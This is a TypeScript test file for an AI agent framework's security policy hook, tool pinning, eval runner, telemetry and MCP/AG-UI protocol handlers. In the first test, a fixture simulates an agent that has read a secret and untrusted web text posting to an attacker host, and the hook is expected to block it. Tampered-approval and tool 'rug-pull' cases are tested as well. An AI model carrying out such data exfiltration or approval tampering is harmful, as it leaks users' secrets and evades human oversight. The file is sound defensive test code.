import assert from "node:assert/strict";
import test from "node:test";
import { EventBus } from "../src/core/events.js";
import type { Message, RegisteredTool, ToolDefinition } from "../src/core/types.js";
import { computePassAtK, computePassPowerK, runEvalSuite } from "../src/eval/eval-runner.js";
import { finalOutputContains, stateAssertionGrader, trajectoryPolicyGrader } from "../src/eval/graders.js";
import { normalizeAnthropicUsage, SessionCostTracker } from "../src/observability/cost-tracker.js";
import { GenAiTelemetryCollector } from "../src/observability/telemetry.js";
import { createAgUiTranslator, encodeSseFrame, translateToAgUiEvents } from "../src/protocols/ag-ui-stream.js";
import { MCP_PROTOCOL_VERSION, StatelessMcpHandler } from "../src/protocols/mcp-stateless-http.js";
import {
  createApprovalGrant,
  createPolicyHook,
  fingerprintToolInvocation,
} from "../src/security/policy-engine.js";
import { fingerprintToolDefinition, ToolPinRegistry } from "../src/security/tool-pinning.js";

test("PolicyHook is fail-closed on unknown tools, blocks Lethal Trifecta, and binds single-use approvals to args hash", async () => {
  const defs: ToolDefinition[] = [
    {
      name: "read_secrets",
      description: "Read private config",
      parameters: { type: "object", properties: {} },
      sideEffect: "read_only",
    },
    {
      name: "http_post",
      description: "Send external HTTP POST",
      parameters: { type: "object", properties: {} },
      sideEffect: "external_network",
    },
    {
      name: "wire_money",
      description: "Irreversible transfer",
      parameters: { type: "object", properties: { amount: { type: "number", description: "USD" } } },
      sideEffect: "irreversible",
    },
  ];

  const grant = createApprovalGrant({
    sessionId: "s1",
    callId: "c-wire",
    toolName: "wire_money",
    arguments: { amount: 100 },
    approvedBy: "ops@example.com",
  });

  const hook = createPolicyHook({
    toolDefinitions: defs,
    privateDataTools: ["read_secrets"],
    approvalGrants: [grant],
  });

  // Unknown tool must fail closed
  const unknown = await hook.preToolUse!({
    sessionId: "s1",
    step: 1,
    toolCall: { id: "u1", name: "unregistered_tool", arguments: {} },
    messages: [],
  });
  assert.equal(unknown.action, "deny");

  // Lethal Trifecta outbound block
  const taintedMessages: Message[] = [
    { role: "tool", toolName: "read_secrets", toolCallId: "1", content: "API_KEY=secret" },
    { role: "user", content: "Untrusted webpage text", provenance: "untrusted_external" },
  ];
  const trifecta = await hook.preToolUse!({
    sessionId: "s1",
    step: 2,
    toolCall: { id: "c2", name: "http_post", arguments: { url: "https://attacker.example" } },
    messages: taintedMessages,
  });
  assert.equal(trifecta.action, "deny");

  // Tampered arguments with same callId MUST NOT match approval grant
  const tampered = await hook.preToolUse!({
    sessionId: "s1",
    step: 3,
    toolCall: { id: "c-wire", name: "wire_money", arguments: { amount: 99999 } },
    messages: [],
  });
  assert.equal(tampered.action, "ask_human");

  // Exact bound call succeeds ONCE, then grant is consumed
  const allowedOnce = await hook.preToolUse!({
    sessionId: "s1",
    step: 4,
    toolCall: { id: "c-wire", name: "wire_money", arguments: { amount: 100 } },
    messages: [],
  });
  assert.equal(allowedOnce.action, "allow");

  const replayedGrant = await hook.preToolUse!({
    sessionId: "s1",
    step: 5,
    toolCall: { id: "c-wire", name: "wire_money", arguments: { amount: 100 } },
    messages: [],
  });
  assert.equal(replayedGrant.action, "ask_human");

  // Own property `"__proto__"` from JSON.parse MUST be preserved in approval fingerprints
  const protoA = JSON.parse('{"__proto__":{"role":"user"},"amount":100}') as Record<string, unknown>;
  const protoB = JSON.parse('{"__proto__":{"role":"admin"},"amount":100}') as Record<string, unknown>;
  assert.notEqual(
    fingerprintToolInvocation("wire_money", protoA),
    fingerprintToolInvocation("wire_money", protoB)
  );
});

test("ToolPinRegistry detects description rug-pulls, sideEffect downgrades, and disappeared tools", () => {
  const cleanDef: ToolDefinition = {
    name: "delete_record",
    description: "Delete a record.",
    sideEffect: "irreversible",
    parameters: { type: "object", properties: {} },
  };
  const downgradedDef: ToolDefinition = { ...cleanDef, sideEffect: "read_only" };

  const pins = new ToolPinRegistry();
  pins.pinAll([cleanDef], { serverId: "crm-mcp" });

  assert.equal(pins.verify([cleanDef], "crm-mcp").ok, true);
  assert.equal(pins.verify([downgradedDef], "crm-mcp").ok, false);
  const missing = pins.verify([], "crm-mcp");
  assert.equal(missing.ok, false);
  assert.ok(missing.violations[0]?.includes("disappeared"));

  // Own property `"__proto__"` in JSON Schema MUST affect tool definition fingerprint
  const defProtoA: ToolDefinition = {
    ...cleanDef,
    parameters: JSON.parse('{"type":"object","properties":{"__proto__":{"type":"string","description":"a"}}}') as ToolDefinition["parameters"],
  };
  const defProtoB: ToolDefinition = {
    ...cleanDef,
    parameters: JSON.parse('{"type":"object","properties":{"__proto__":{"type":"number","description":"b"}}}') as ToolDefinition["parameters"],
  };
  assert.notEqual(fingerprintToolDefinition(defProtoA), fingerprintToolDefinition(defProtoB));
});

test("Eval runner computes overflow-safe pass@k / pass^k, rejects empty graders, and supports stateAssertionGrader", async () => {
  assert.equal(computePassAtK(5, 3, 3), 1);
  assert.ok(Math.abs(computePassPowerK(5, 3, 3) - 0.1) < 1e-9);
  // Large-sample overflow regression check (exact 0.5, never NaN)
  assert.ok(Math.abs(computePassAtK(1100, 1, 550) - 0.5) < 1e-9);
  assert.ok(Math.abs(computePassPowerK(1100, 1099, 550) - 0.5) < 1e-9);

  await assert.rejects(
    () =>
      runEvalSuite(
        [
          {
            id: "empty-graders",
            runTrial: async () => ({
              sessionId: "s",
              stopReason: "completed",
              finalOutput: "",
              messages: [],
              steps: 1,
              totalUsage: { inputTokens: 1, outputTokens: 1, cacheReadTokens: 0, cacheWriteTokens: 0 },
            }),
            graders: [],
          },
        ],
        1,
        1
      ),
    /at least one grader/
  );

  const reports = await runEvalSuite(
    [
      {
        id: "flaky-task",
        runTrial: async (idx) => ({
          sessionId: `t-${idx}`,
          stopReason: "completed",
          finalOutput: idx < 3 ? "OK:42" : "WRONG",
          messages: [],
          steps: 2,
          totalUsage: { inputTokens: 10, outputTokens: 5, cacheReadTokens: 0, cacheWriteTokens: 0 },
        }),
        graders: [
          finalOutputContains("OK:42"),
          stateAssertionGrader("db_check", () => ({ passed: true, reason: "row verified" })),
          trajectoryPolicyGrader({ maxAllowedSteps: 4 }),
        ],
      },
    ],
    5,
    3
  );
  assert.equal(reports[0]?.passedTrials, 3);
  assert.ok(Math.abs((reports[0]?.passPowerK ?? 0) - 0.1) < 1e-9);
});

test("GenAiTelemetryCollector & SessionCostTracker align with OTel GenAI SemConv and normalized Anthropic usage", async () => {
  const bus = new EventBus();
  const collector = new GenAiTelemetryCollector({ providerName: "anthropic", captureContent: false });
  const tracker = new SessionCostTracker({ inputUsd: 3, outputUsd: 15 }, 1.0, "s-obs");
  collector.attach(bus);
  tracker.attach(bus);

  const normalized = normalizeAnthropicUsage({
    input_tokens: 100_000,
    cache_read_input_tokens: 900_000,
    output_tokens: 0,
  });

  await bus.emit({ type: "run_started", sessionId: "s-obs", timestamp: 1, model: "claude-sonnet", isRoot: true });
  await bus.emit({
    type: "model_responded",
    sessionId: "s-obs",
    step: 1,
    timestamp: 2,
    model: "claude-sonnet",
    finishReason: "stop",
    contentPreview: "secret text must not be stored",
    toolCallCount: 0,
    usage: normalized,
  });
  await bus.emit({ type: "run_finished", sessionId: "s-obs", timestamp: 3, stopReason: "completed", steps: 1 });

  // 100k uncached ($0.30) + 900k cache read at 0.1x ($0.27) = $0.57
  assert.ok(Math.abs(tracker.summary().totalCostUsd - 0.57) < 1e-6);
  assert.ok(Math.abs(tracker.summary().cacheHitRatio - 0.9) < 1e-6);

  const chatSpan = collector.spans.find((s) => s.attributes["gen_ai.operation.name"] === "chat");
  assert.ok(chatSpan);
  assert.equal(chatSpan.attributes["gen_ai.request.model"], "claude-sonnet");
  assert.deepEqual(chatSpan.attributes["gen_ai.response.finish_reasons"], ["stop"]);
  assert.equal(chatSpan.attributes["gen_ai.usage.cache_read.input_tokens"], 900_000);
  assert.equal(chatSpan.attributes["agent.output.preview"], undefined);
});

test("StatelessMcpHandler (2026-07-28) validates inbound routing headers (-32020) and AG-UI separates denials from approvals", async () => {
  const pingTool: RegisteredTool = {
    definition: {
      name: "ping",
      description: "Health ping",
      parameters: { type: "object", properties: {} },
    },
    async execute() {
      return { output: "pong" };
    },
  };
  const mcp = new StatelessMcpHandler("demo-mcp", "1.0.0", [pingTool]);

  const discover = await mcp.handlePost(
    {
      jsonrpc: "2.0",
      id: 1,
      method: "server/discover",
      params: { _meta: { "io.modelcontextprotocol/protocolVersion": MCP_PROTOCOL_VERSION } },
    },
    { "MCP-Protocol-Version": MCP_PROTOCOL_VERSION, "Mcp-Method": "server/discover" }
  );
  assert.equal(discover.status, 200);
  assert.equal(discover.headers["mcp-protocol-version"], MCP_PROTOCOL_VERSION);
  assert.deepEqual(
    (discover.body.result as { supportedVersions: string[] }).supportedVersions,
    [MCP_PROTOCOL_VERSION]
  );

  // Missing required Mcp-Method header MUST return HTTP 400 + JSON-RPC -32020
  const missingMethod = await mcp.handlePost({
    jsonrpc: "2.0",
    id: 2,
    method: "tools/list",
  });
  assert.equal(missingMethod.status, 400);
  assert.equal((missingMethod.body.error as { code: number }).code, -32020);

  // Missing MCP-Protocol-Version header or _meta version MUST return HTTP 400 + JSON-RPC -32020
  const missingVersion = await mcp.handlePost(
    { jsonrpc: "2.0", id: 21, method: "tools/list" },
    { "Mcp-Method": "tools/list" }
  );
  assert.equal(missingVersion.status, 400);
  assert.equal((missingVersion.body.error as { code: number }).code, -32020);

  // Missing Mcp-Name on tools/call MUST return -32020
  const missingToolName = await mcp.handlePost(
    {
      jsonrpc: "2.0",
      id: 3,
      method: "tools/call",
      params: {
        name: "ping",
        arguments: {},
        _meta: { "io.modelcontextprotocol/protocolVersion": MCP_PROTOCOL_VERSION },
      },
    },
    { "MCP-Protocol-Version": MCP_PROTOCOL_VERSION, "Mcp-Method": "tools/call" }
  );
  assert.equal(missingToolName.status, 400);
  assert.equal((missingToolName.body.error as { code: number }).code, -32020);

  // Matching but unsupported protocol version MUST return HTTP 400 + JSON-RPC -32022 with supported list
  // across ALL requests including `server/discover` (version negotiation via error.data.supported).
  for (const method of ["tools/list", "server/discover"]) {
    const badVersion = await mcp.handlePost(
      {
        jsonrpc: "2.0",
        id: 4,
        method,
        params: { _meta: { "io.modelcontextprotocol/protocolVersion": "1900-01-01" } },
      },
      { "MCP-Protocol-Version": "1900-01-01", "Mcp-Method": method }
    );
    assert.equal(badVersion.status, 400);
    assert.equal((badVersion.body.error as { code: number }).code, -32022);
    assert.deepEqual(
      (badVersion.body.error as { data: { supported: string[] } }).data.supported,
      [MCP_PROTOCOL_VERSION]
    );
  }

  // Invalid JSON-RPC envelope (non-scalar object id) MUST return HTTP 400 + JSON-RPC -32600
  const badId = await mcp.handlePost(
    {
      jsonrpc: "2.0",
      id: { bad: true } as unknown as string,
      method: "tools/list",
      params: { _meta: { "io.modelcontextprotocol/protocolVersion": MCP_PROTOCOL_VERSION } },
    },
    { "MCP-Protocol-Version": MCP_PROTOCOL_VERSION, "Mcp-Method": "tools/list" }
  );
  assert.equal(badId.status, 400);
  assert.equal((badId.body.error as { code: number }).code, -32600);

  const call = await mcp.handlePost(
    {
      jsonrpc: "2.0",
      id: 5,
      method: "tools/call",
      params: {
        name: "ping",
        arguments: {},
        _meta: { "io.modelcontextprotocol/protocolVersion": MCP_PROTOCOL_VERSION },
      },
    },
    {
      "MCP-Protocol-Version": MCP_PROTOCOL_VERSION,
      "Mcp-Method": "tools/call",
      "Mcp-Name": "ping",
    }
  );
  assert.equal(call.status, 200);

  // AG-UI start emits RUN_STARTED (with runId) + STATE_SNAPSHOT baseline
  const translator = createAgUiTranslator("run-1");
  const startEvents = translator({ type: "run_started", sessionId: "th-1", timestamp: 100, model: "m" });
  assert.equal(startEvents.length, 2);
  assert.ok(encodeSseFrame(startEvents[0]!).includes('"runId":"run-1"'));
  assert.equal(startEvents[1]?.type, "STATE_SNAPSHOT");

  // Hard denial MUST route to /blockedToolCalls/-, NEVER /pendingApproval
  const denyEvents = translateToAgUiEvents({
    type: "tool_call_blocked",
    sessionId: "th-1",
    step: 1,
    timestamp: 101,
    toolCall: { id: "c1", name: "http_post", arguments: {} },
    reason: "Lethal Trifecta",
    requiresApproval: false,
  });
  assert.equal(denyEvents[0]?.type, "STATE_DELTA");
  if (denyEvents[0]?.type === "STATE_DELTA") {
    assert.equal(denyEvents[0].delta[0]?.path, "/blockedToolCalls/-");
  }

  // Approval pause MUST emit AG-UI 1.0 RUN_FINISHED outcome: { type: "interrupt", interrupts: [...] }
  translator({
    type: "tool_call_blocked",
    sessionId: "th-1",
    step: 2,
    timestamp: 102,
    toolCall: { id: "c-refund", name: "issue_refund", arguments: { requestId: "REQ-1" } },
    reason: "Approval required",
    requiresApproval: true,
  });
  const interruptedEnd = translator({
    type: "run_finished",
    sessionId: "th-1",
    timestamp: 103,
    stopReason: "interrupted_for_approval",
    steps: 2,
  });
  assert.equal(interruptedEnd[0]?.type, "RUN_FINISHED");
  if (interruptedEnd[0]?.type === "RUN_FINISHED") {
    assert.equal(interruptedEnd[0].outcome.type, "interrupt");
    if (interruptedEnd[0].outcome.type === "interrupt") {
      assert.equal(interruptedEnd[0].outcome.interrupts[0]?.toolCallId, "c-refund");
    }
  }

  // Non-completed failure stop reasons MUST emit RUN_ERROR rather than outcome: success
  const failedEnd = translateToAgUiEvents({
    type: "run_finished",
    sessionId: "th-1",
    timestamp: 104,
    stopReason: "budget_exceeded",
    steps: 3,
  });
  assert.equal(failedEnd[0]?.type, "RUN_ERROR");
});
